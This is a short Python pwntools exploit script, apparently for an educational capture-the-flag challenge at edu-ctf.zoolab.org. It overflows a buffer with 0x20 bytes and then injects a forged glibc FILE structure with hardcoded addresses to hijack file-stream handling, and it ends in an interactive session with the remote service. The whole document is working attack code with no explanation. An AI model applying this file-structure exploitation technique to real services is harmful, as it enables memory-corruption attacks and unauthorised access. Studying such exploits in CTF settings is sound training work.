from pwn import *
from struct import pack
context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']

r = remote('edu-ctf.zoolab.org',10009)

fake_ck = flat(
    0xfbad0000, 
    0x0,
    0x0,
    0x0,
    0x404070, 
    0x0,
    0x0,
    0x404070, 
    0x404070 + 0x5,
    0x0,
    0x0,
    0x0,
    0x0,
    0x7ffff7fa86a0,
    0x0,
)

r.sendline('A' * 0x20 + fake_ck)
r.interactive()